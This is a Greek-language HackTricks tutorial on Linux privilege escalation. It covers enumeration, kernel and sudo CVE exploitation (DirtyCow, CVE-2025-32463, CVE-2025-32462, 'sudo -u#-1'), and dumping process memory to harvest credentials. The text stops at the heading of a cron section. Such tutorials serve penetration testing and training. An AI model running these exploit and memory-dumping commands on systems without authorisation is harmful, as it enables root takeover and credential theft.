# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Κλιμάκωση προνομίων Linux

{{#include ../../../banners/hacktricks-training.md}}

Για ευρύτερο υπόβαθρο και ιστορικές ροές εργασιών απαρίθμησης, συμβουλευτείτε τα g0tmi1k, Payatu, SANS, LPE Workshop, Linux-Privilege-Escalation και linux-private-i που αναφέρονται στις παραπομπές.<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>Πληροφορίες συστήματος

### <span class="translation-source-anchor" id="os-info"></span>Πληροφορίες λειτουργικού συστήματος

Ας ξεκινήσουμε συλλέγοντας πληροφορίες για το λειτουργικό σύστημα που εκτελείται

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### Διαδρομή

Αν **έχετε δικαιώματα εγγραφής σε οποιονδήποτε φάκελο μέσα στη μεταβλητή `PATH`** , ίσως μπορέσετε να παραβιάσετε ορισμένες βιβλιοθήκες ή δυαδικά αρχεία:

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>Πληροφορίες περιβάλλοντος

Υπάρχουν ενδιαφέρουσες πληροφορίες, κωδικοί πρόσβασης ή κλειδιά API στις μεταβλητές περιβάλλοντος;

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>Εκμεταλλεύσεις πυρήνα

Ελέγξτε την έκδοση του πυρήνα και αν υπάρχει κάποια εκμετάλλευση που μπορεί να χρησιμοποιηθεί για κλιμάκωση προνομίων

Η [ενότητα Kernel/LPE/CVE](../../main-system-information/kernel-lpe-cves/README.md) συγκεντρώνει περιπτώσεις τοπικής κλιμάκωσης και συνδέσμους προς εκτενέστερες αναλύσεις του πυρήνα Linux στην ενότητα Binary Exploitation. Επαληθεύστε την επηρεαζόμενη έκδοση και τη διαμόρφωση προτού δοκιμάσετε μια μελέτη περίπτωσης.

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

Μπορείτε να βρείτε μια καλή λίστα ευάλωτων πυρήνων και μερικές ήδη **μεταγλωττισμένες εκμεταλλεύσεις** εδώ: [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) και [εκμεταλλεύσεις του exploitdb](https://gitlab.com/exploit-database/exploitdb-bin-sploits).<sup>[[12]](#references)</sup>\
Άλλοι ιστότοποι όπου μπορείτε να βρείτε μερικές **μεταγλωττισμένες εκμεταλλεύσεις**: [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

Για να εξαγάγετε όλες τις ευάλωτες εκδόσεις πυρήνα από εκείνον τον ιστότοπο, μπορείτε να κάνετε τα εξής:

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

Εργαλεία που μπορούν να βοηθήσουν στην αναζήτηση εκμεταλλεύσεων πυρήνα:

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py) (εκτελείται ΣΤΟ θύμα, ελέγχει μόνο εκμεταλλεύσεις για τον πυρήνα 2.x)

Να **αναζητάτε πάντα την έκδοση του πυρήνα στο Google**· ίσως αναφέρεται σε κάποια εκμετάλλευση πυρήνα, οπότε θα είστε βέβαιοι ότι η συγκεκριμένη εκμετάλλευση είναι έγκυρη.

Πρόσθετες τεχνικές εκμετάλλευσης του πυρήνα:

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### CVE-2016-5195 (DirtyCow)

Κλιμάκωση προνομίων Linux - Πυρήνας Linux <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Έκδοση sudo

Με βάση τις ευάλωτες εκδόσεις του sudo που εμφανίζονται στο:

```bash
searchsploit sudo
```

Μπορείτε να ελέγξετε αν η έκδοση του sudo είναι ευάλωτη χρησιμοποιώντας αυτήν την εντολή grep.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### Sudo < 1.9.17p1

Το upstream sudo **από την έκδοση 1.9.14 έως την 1.9.17** επιτρέπει σε μη προνομιούχους τοπικούς χρήστες να αποκτήσουν δικαιώματα root μέσω της επιλογής `--chroot`, όταν το sudo φορτώνει το `/etc/nsswitch.conf` από κατάλογο που ελέγχει ο χρήστης· το upstream διόρθωσε το πρόβλημα στην έκδοση **1.9.17p1**. Ελέγξτε κάθε εκτελέσιμο αρχείο sudo με bit setuid για root στις σχετικές διαδρομές, καθώς η εντολή `sudo -V` αναφέρει μόνο το δυαδικό αρχείο που επιλέγεται μέσω του `PATH`. Τα πακέτα διανομών ενδέχεται να περιλαμβάνουν τη διόρθωση μέσω backport χωρίς να αλλάζει η συμβολοσειρά έκδοσης upstream, επομένως επαληθεύστε και την κατάσταση του πακέτου από τον προμηθευτή. Δείτε τη [συμβουλή του συντηρητή του sudo](https://www.openwall.com/lists/oss-security/2025/06/30/3).<sup>[[28]](#references)[[29]](#references)</sup>

Ακολουθεί ένα [PoC](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot) για την εκμετάλλευση αυτής της [ευπάθειας](https://nvd.nist.gov/vuln/detail/CVE-2025-32463). Πριν εκτελέσετε το exploit, βεβαιωθείτε ότι η έκδοση του `sudo` είναι ευάλωτη και ότι υποστηρίζει τη δυνατότητα `chroot`.  

Για περισσότερες πληροφορίες, ανατρέξτε στην αρχική [συμβουλή για την ευπάθεια](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/).<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>Παράκαμψη κανόνων sudo βάσει κεντρικού υπολογιστή (CVE-2025-32462)

Το upstream sudo **από την έκδοση 1.8.8 έως την 1.9.17** μπορεί να αξιολογήσει κανόνες sudoers βάσει κεντρικού υπολογιστή χρησιμοποιώντας το **όνομα κεντρικού υπολογιστή που παρέχεται από τον χρήστη** από το `sudo -h <host>` αντί για το **πραγματικό όνομα κεντρικού υπολογιστή**· το upstream διόρθωσε το πρόβλημα στην έκδοση **1.9.17p1**. Ο χρήστης πρέπει και πάλι να διαθέτει αντίστοιχη καταχώριση sudoers στον επιλεγμένο κεντρικό υπολογιστή. Ελέγξτε επίσης τα backport του προμηθευτή, τα εναλλακτικά δυαδικά αρχεία sudo και την τοπική πολιτική. Δείτε τη [συμβουλή του συντηρητή του sudo](https://www.openwall.com/lists/oss-security/2025/06/30/2).<sup>[[29]](#references)</sup>

Requirements:
- Ευάλωτη έκδοση sudo
- Κανόνες sudoers για συγκεκριμένο κεντρικό υπολογιστή (ο κεντρικός υπολογιστής δεν είναι ούτε το τρέχον όνομα κεντρικού υπολογιστή ούτε `ALL`)

Παράδειγμα μοτίβου sudoers:

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

Εκμετάλλευση μέσω πλαστογράφησης του επιτρεπόμενου κεντρικού υπολογιστή:

```bash
sudo -h devbox id
sudo -h devbox -i
```

Αν η επίλυση του επιλεγμένου ονόματος καθυστερεί, επαληθεύστε πώς επιλύεται αυτό το όνομα στον κεντρικό υπολογιστή. Το ότι ένα όνομα εμφανίζεται σε ένα αρχείο καταγραφής ή ρυθμίσεων δεν σημαίνει ότι μπορεί να επιλυθεί, ενώ η τροποποίηση του `/etc/hosts` συνήθως απαιτεί προνομιούχα δικαιώματα εγγραφής.

#### sudo < v1.8.28

Αυτή η [παράκαμψη του upstream για το Runas UID](https://ubuntu.com/security/CVE-2019-14287) απαιτεί έναν ενεργό κανόνα sudo που επιτρέπει την εκτέλεση μιας εντολής ως οποιοσδήποτε χρήστης `ALL`, εξαιρώντας τον root, όπως ο `(ALL, !root) /bin/bash`. Ο καλών πρέπει επίσης να έχει δικαίωμα χρήσης αυτού του κανόνα, συμπεριλαμβανομένης τυχόν απαίτησης ελέγχου ταυτότητας. Ελέγξτε τη συμβουλή για το εγκατεστημένο πακέτο: οι προμηθευτές ενσωμάτωσαν τη διόρθωση μέσω backport σε εκδόσεις των οποίων η εμφανιζόμενη έκδοση upstream εξακολουθεί να είναι μικρότερη από 1.8.28. Ένας κανόνας `!root` ή μια παλιά έκδοση από μόνη της δεν επιβεβαιώνει την έκθεση σε κίνδυνο. Μην δοκιμάζετε μια προνομιούχα εντολή κατά την παθητική απαρίθμηση.

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Η επαλήθευση της υπογραφής του dmesg απέτυχε

Δείτε το **κουτί smasher2 του HTB** για ένα **παράδειγμα** του τρόπου με τον οποίο θα μπορούσε να γίνει εκμετάλλευση αυτής της ευπάθειας

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>Περαιτέρω απαρίθμηση στοιχείων συστήματος

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>Εντοπίστε τις πιθανές άμυνες

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SELinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>Διαφυγή από κοντέινερ

Αν βρίσκεστε μέσα σε κοντέινερ, ξεκινήστε από την ενότητα για την ασφάλεια κοντέινερ που ακολουθεί και, στη συνέχεια, μεταβείτε στις σελίδες κατάχρησης που αφορούν το συγκεκριμένο περιβάλλον εκτέλεσης:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>Μονάδες δίσκου

Ελέγξτε **τι είναι προσαρτημένο και τι όχι**, πού και γιατί. Αν κάτι δεν είναι προσαρτημένο, μπορείτε να δοκιμάσετε να το προσαρτήσετε και να ελέγξετε για ιδιωτικές πληροφορίες

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>Χρήσιμο λογισμικό

Εντοπίστε χρήσιμα εκτελέσιμα αρχεία

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

Επίσης, ελέγξτε αν **είναι εγκατεστημένος κάποιος μεταγλωττιστής**. Αυτό είναι χρήσιμο αν χρειαστεί να χρησιμοποιήσετε κάποιο exploit πυρήνα, καθώς συνιστάται η μεταγλώττισή του στο μηχάνημα όπου πρόκειται να το χρησιμοποιήσετε (ή σε κάποιο παρόμοιο)

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>Εγκατεστημένο ευάλωτο λογισμικό

Ελέγξτε την **έκδοση των εγκατεστημένων πακέτων και υπηρεσιών**. Ίσως υπάρχει κάποια παλιά έκδοση του Nagios (για παράδειγμα), η οποία θα μπορούσε να αξιοποιηθεί για την κλιμάκωση προνομίων…\
Συνιστάται να ελέγξετε χειροκίνητα την έκδοση του πιο ύποπτου εγκατεστημένου λογισμικού.

```bash
dpkg -l #Debian
rpm -qa #Centos
```

Αν έχετε πρόσβαση SSH στο μηχάνημα, μπορείτε επίσης να χρησιμοποιήσετε το **OpenVAS** για να ελέγξετε αν υπάρχει εγκατεστημένο στο μηχάνημα παρωχημένο και ευάλωτο λογισμικό.

> [!NOTE] > _Σημειώστε ότι αυτές οι εντολές εμφανίζουν πολλές πληροφορίες, οι περισσότερες από τις οποίες είναι άχρηστες. Επομένως, συνιστάται να χρησιμοποιήσετε εφαρμογές όπως το OpenVAS ή παρόμοιες, οι οποίες ελέγχουν αν κάποια εγκατεστημένη έκδοση λογισμικού είναι ευάλωτη σε γνωστά exploits_

## <span class="translation-source-anchor" id="processes"></span>Διεργασίες

Ρίξτε μια ματιά στο **ποιες διεργασίες** εκτελούνται και ελέγξτε αν κάποια διεργασία έχει **περισσότερα προνόμια από όσα θα έπρεπε** (για παράδειγμα, εκτελείται το Tomcat από τον root;)

```bash
ps aux
ps -ef
top -n 1
```

Ελέγχετε πάντα αν εκτελούνται πιθανά [**προγράμματα αποσφαλμάτωσης electron/cef/chromium**· μπορείτε να τα εκμεταλλευτείτε για να κλιμακώσετε τα προνόμιά σας](../../software-information/electron-cef-chromium-debugger-abuse.md). Το **Linpeas** τα εντοπίζει ελέγχοντας την παράμετρο `--inspect` στη γραμμή εντολών της διεργασίας.\
Επίσης **ελέγξτε τα δικαιώματά σας στα εκτελέσιμα αρχεία των διεργασιών**· ίσως μπορείτε να αντικαταστήσετε κάποιο.

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>Αλυσίδες γονικών-θυγατρικών διεργασιών μεταξύ χρηστών

Μια θυγατρική διεργασία που εκτελείται με **διαφορετικό χρήστη** από τη γονική της δεν είναι αυτομάτως κακόβουλη, αλλά αποτελεί χρήσιμο **σήμα για αρχική διαλογή**. Ορισμένες μεταβάσεις είναι αναμενόμενες (ο `root` εκκινεί μια υπηρεσία με χρήστη υπηρεσίας, οι διαχειριστές σύνδεσης δημιουργούν διεργασίες συνεδρίας), αλλά ασυνήθιστες αλυσίδες μπορεί να αποκαλύψουν περιτυλίγματα, βοηθητικά εργαλεία εντοπισμού σφαλμάτων, μηχανισμούς διατήρησης πρόσβασης ή αδύναμα όρια εμπιστοσύνης χρόνου εκτέλεσης.

Γρήγορος έλεγχος:

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

Αν εντοπίσετε μια απρόσμενη αλυσίδα, εξετάστε τη γραμμή εντολών της γονικής διεργασίας και όλα τα αρχεία που επηρεάζουν τη συμπεριφορά της (`config`, `EnvironmentFile`, βοηθητικά σενάρια, κατάλογος εργασίας, εγγράψιμα ορίσματα). Σε αρκετές πραγματικές διαδρομές κλιμάκωσης προνομίων, η ίδια η θυγατρική διεργασία δεν ήταν εγγράψιμη, αλλά ήταν εγγράψιμη η **διαμόρφωση που ελέγχεται από τη γονική διεργασία** ή η αλυσίδα βοηθητικών εργαλείων.

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>Διαγραμμένα εκτελέσιμα και αρχεία ανοιχτά μετά τη διαγραφή τους

Τα τεχνουργήματα χρόνου εκτέλεσης είναι συχνά ακόμη προσβάσιμα **μετά τη διαγραφή**. Αυτό είναι χρήσιμο τόσο για την κλιμάκωση προνομίων όσο και για την ανάκτηση στοιχείων από μια διεργασία που έχει ήδη ανοιχτά ευαίσθητα αρχεία.

Ελέγξτε για διαγραμμένα εκτελέσιμα:

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

Αν το `/proc/<PID>/exe` δείχνει στο `(deleted)`, η διεργασία εξακολουθεί να εκτελεί την παλιά εικόνα του δυαδικού αρχείου από τη μνήμη. Αυτό αποτελεί ισχυρή ένδειξη για περαιτέρω διερεύνηση, επειδή:

- το διαγραμμένο εκτελέσιμο μπορεί να περιέχει ενδιαφέρουσες συμβολοσειρές ή διαπιστευτήρια
- η εκτελούμενη διεργασία μπορεί να εξακολουθεί να εκθέτει χρήσιμους περιγραφείς αρχείων
- ένα διαγραμμένο εκτελέσιμο με αυξημένα προνόμια μπορεί να υποδεικνύει πρόσφατη παραποίηση ή απόπειρα εκκαθάρισης

Συλλέξτε καθολικά αρχεία ανοιχτά μετά τη διαγραφή τους:

```bash
lsof +L1
```

Αν εντοπίσετε έναν ενδιαφέροντα περιγραφέα, ανακτήστε το αρχείο απευθείας:

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

Αυτό είναι ιδιαίτερα χρήσιμο όταν μια διεργασία έχει ακόμη ανοιχτό ένα διαγραμμένο μυστικό, σενάριο, εξαγωγή βάσης δεδομένων ή αρχείο σημαίας.

### <span class="translation-source-anchor" id="process-monitoring"></span>Παρακολούθηση διεργασιών

Μπορείτε να χρησιμοποιήσετε εργαλεία όπως το [**pspy**](https://github.com/DominicBreuker/pspy) για να παρακολουθείτε διεργασίες. Αυτό μπορεί να είναι πολύ χρήσιμο για τον εντοπισμό ευάλωτων διεργασιών που εκτελούνται συχνά ή όταν πληρούνται ορισμένες προϋποθέσεις.

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>Linux ProcMon μέσω sudo

Το [ProcMon για Linux](https://github.com/microsoft/ProcMon-for-Linux) μπορεί να καταγράφει επιλεγμένες διεργασίες και κλήσεις συστήματος και να αποθηκεύει ένα ίχνος SQLite. Αν το `sudo -l` επιτρέπει μια εντολή `procmon` χωρίς περιορισμούς με δυνατότητα εκτέλεσης ως root, εξετάστε αν θα μπορούσε να παρακολουθεί τα δεδομένα εισόδου ή εξόδου μιας διεργασίας άλλου χρήστη. Το δικαίωμα αποτελεί μόνο αφορμή για έλεγχο: σημασία έχουν επίσης η υποστήριξη του tracer, η ισχύουσα πολιτική και η δραστηριότητα μιας κατάλληλης διεργασίας. Τα αρχεία ιχνών μπορεί να περιέχουν μυστικά, γι' αυτό εξετάζετε προσεκτικά τις εξουσιοδοτημένες εξαγωγές και αποφεύγετε τη συλλογή δεδομένων από άσχετες διεργασίες.

### <span class="translation-source-anchor" id="process-memory"></span>Μνήμη διεργασιών

Ορισμένες υπηρεσίες ενός διακομιστή αποθηκεύουν **διαπιστευτήρια σε απλό κείμενο στη μνήμη**.\
Συνήθως χρειάζεστε **δικαιώματα root** για να διαβάσετε τη μνήμη διεργασιών που ανήκουν σε άλλους χρήστες, επομένως αυτό είναι συνήθως πιο χρήσιμο όταν έχετε ήδη δικαιώματα root και θέλετε να εντοπίσετε περισσότερα διαπιστευτήρια.\
Ωστόσο, να θυμάστε ότι **ως απλός χρήστης μπορείτε να διαβάσετε τη μνήμη των διεργασιών που σας ανήκουν**.

> [!WARNING]
> Σημειώστε ότι στις μέρες μας τα περισσότερα μηχανήματα **δεν επιτρέπουν το ptrace από προεπιλογή** , πράγμα που σημαίνει ότι δεν μπορείτε να κάνετε αποτύπωση άλλων διεργασιών που ανήκουν στον μη προνομιούχο χρήστη σας.
>
> Το αρχείο _**/proc/sys/kernel/yama/ptrace_scope**_ ελέγχει την προσβασιμότητα του ptrace:
>
> - **kernel.yama.ptrace_scope = 0**: Μπορεί να γίνει αποσφαλμάτωση όλων των διεργασιών, εφόσον έχουν το ίδιο uid. Έτσι λειτουργούσε παραδοσιακά το ptrace.
> - **kernel.yama.ptrace_scope = 1**: Μπορεί να γίνει αποσφαλμάτωση μόνο μιας διεργασίας-γονέα.
> - **kernel.yama.ptrace_scope = 2**: Μόνο ο διαχειριστής μπορεί να χρησιμοποιήσει το ptrace, καθώς απαιτείται η δυνατότητα CAP_SYS_PTRACE.
> - **kernel.yama.ptrace_scope = 3**: Δεν επιτρέπεται η παρακολούθηση διεργασιών με ptrace. Μόλις οριστεί αυτή η τιμή, απαιτείται επανεκκίνηση για να ενεργοποιηθεί ξανά το ptrace.

Μια διεργασία με το ίδιο UID που ξεκλειδώνει προσωρινά ένα θησαυροφυλάκιο κωδικών πρόσβασης μπορεί να αποτελεί ξεχωριστό όριο ασφαλείας διαπιστευτηρίων. Όταν επιτρέπεται η παρακολούθηση, μια ενεργή διεργασία που επιτρέπει την αποτύπωσή της μπορεί να αποκαλύψει τον κωδικό πρόσβασης του θησαυροφυλακίου μέσω των κλήσεων συστήματος εισόδου ή της μνήμης της, παρότι το ίδιο το κρυπτογραφημένο αρχείο του θησαυροφυλακίου παραμένει προστατευμένο. Το `ptrace_scope=0` είναι μόνο μία από τις προϋποθέσεις: σημασία έχουν επίσης τα διαπιστευτήρια που ταιριάζουν, η δυνατότητα αποτύπωσης της διεργασίας-στόχου, άλλες μονάδες ασφαλείας του Linux και η διάρκεια ζωής της διεργασίας. Για να γίνει ένας λογαριασμός στο θησαυροφυλάκιο σύνδεση Unix root, απαιτείται ξεχωριστός έλεγχος επαναχρησιμοποίησης διαπιστευτηρίων. Η συνήθης απαρίθμηση θα πρέπει να αναφέρει την πολιτική και τις πιθανές διαδρομές διεργασιών ή θησαυροφυλακίων, όχι να καταγράφει την είσοδο ή να εμφανίζει μυστικά. Δείτε την [τεκμηρίωση του Yama στον πυρήνα](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html) και τους [ελέγχους πρόσβασης ptrace](https://man7.org/linux/man-pages/man2/ptrace.2.html).

#### GDB

Αν έχετε πρόσβαση στη μνήμη μιας υπηρεσίας FTP (για παράδειγμα), μπορείτε να λάβετε το heap και να αναζητήσετε εκεί τα διαπιστευτήριά της.

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>Σενάριο GDB

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps και /proc/$pid/mem

Για ένα συγκεκριμένο αναγνωριστικό διεργασίας, το **maps δείχνει πώς είναι αντιστοιχισμένη η μνήμη στον** εικονικό χώρο διευθύνσεων αυτής της διεργασίας· δείχνει επίσης τα **δικαιώματα κάθε αντιστοιχισμένης περιοχής**. Το ψευδοαρχείο **mem** **εκθέτει την ίδια τη μνήμη της διεργασίας**. Από το αρχείο **maps** γνωρίζουμε ποιες **περιοχές μνήμης είναι αναγνώσιμες** και τις μετατοπίσεις τους. Χρησιμοποιούμε αυτές τις πληροφορίες για να **μεταβούμε στο κατάλληλο σημείο του αρχείου mem και να αποτυπώσουμε όλες τις αναγνώσιμες περιοχές** σε ένα αρχείο.

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

Το `/dev/mem` παρέχει πρόσβαση στη **φυσική** μνήμη του συστήματος, όχι στην εικονική μνήμη. Ο εικονικός χώρος διευθύνσεων του πυρήνα είναι προσβάσιμος μέσω του /dev/kmem.\
Συνήθως, το `/dev/mem` είναι αναγνώσιμο μόνο από τον χρήστη **root** και την ομάδα **kmem** .

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>ProcDump για Linux

Το ProcDump είναι μια επανεκδοχή για Linux του κλασικού εργαλείου ProcDump από τη συλλογή εργαλείων Sysinternals για Windows. Αποκτήστε το στο [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux)

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>Εργαλεία

Για να αποθηκεύσετε τη μνήμη μιας διεργασίας σε αρχείο, μπορείτε να χρησιμοποιήσετε:

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump) (root) - \_Μπορείτε να αφαιρέσετε χειροκίνητα τις απαιτήσεις για root και να αποθηκεύσετε τη μνήμη της διεργασίας που σας ανήκει
- Σενάριο A.5 από το [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf) (απαιτείται root)

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>Διαπιστευτήρια από τη μνήμη διεργασιών

#### <span class="translation-source-anchor" id="manual-example"></span>Παράδειγμα χειροκίνητης διαδικασίας

Αν διαπιστώσετε ότι εκτελείται η διεργασία ελέγχου ταυτότητας:

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

Μπορείτε να αποθηκεύσετε τη μνήμη της διεργασίας σε αρχείο (δείτε τις προηγούμενες ενότητες για διαφορετικούς τρόπους αποθήκευσης της μνήμης μιας διεργασίας) και να αναζητήσετε διαπιστευτήρια στη μνήμη:

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

Το εργαλείο [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) θα **υποκλέψει διαπιστευτήρια σε απλό κείμενο από τη μνήμη** και από ορισμένα **γνωστά αρχεία**. Για να λειτουργήσει σωστά, απαιτούνται δικαιώματα root.

| Λειτουργία                                           | Όνομα διεργασίας         |
| ------------------------------------------------- | -------------------- |
| Κωδικός πρόσβασης GDM (επιφάνεια εργασίας Kali, επιφάνεια εργασίας Debian)       | gdm-password         |
| Κλειδοθήκη Gnome (επιφάνεια εργασίας Ubuntu, επιφάνεια εργασίας ArchLinux) | gnome-keyring-daemon |
| LightDM (επιφάνεια εργασίας Ubuntu)                          | lightdm              |
| VSFTPd (ενεργές συνδέσεις FTP)                   | vsftpd               |
| Apache2 (Ενεργές συνεδρίες HTTP Basic Auth)         | apache2              |
| OpenSSH (Ενεργές συνεδρίες SSH - χρήση sudo)        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>Κανονικές εκφράσεις αναζήτησης/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>Προγραμματισμένες εργασίες/Cron

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Διεπαφή χρήστη Crontab (alseambusher) που εκτελείται ως root – κλιμάκωση προνομίων μέσω προγραμματιστή εργασιών ιστού

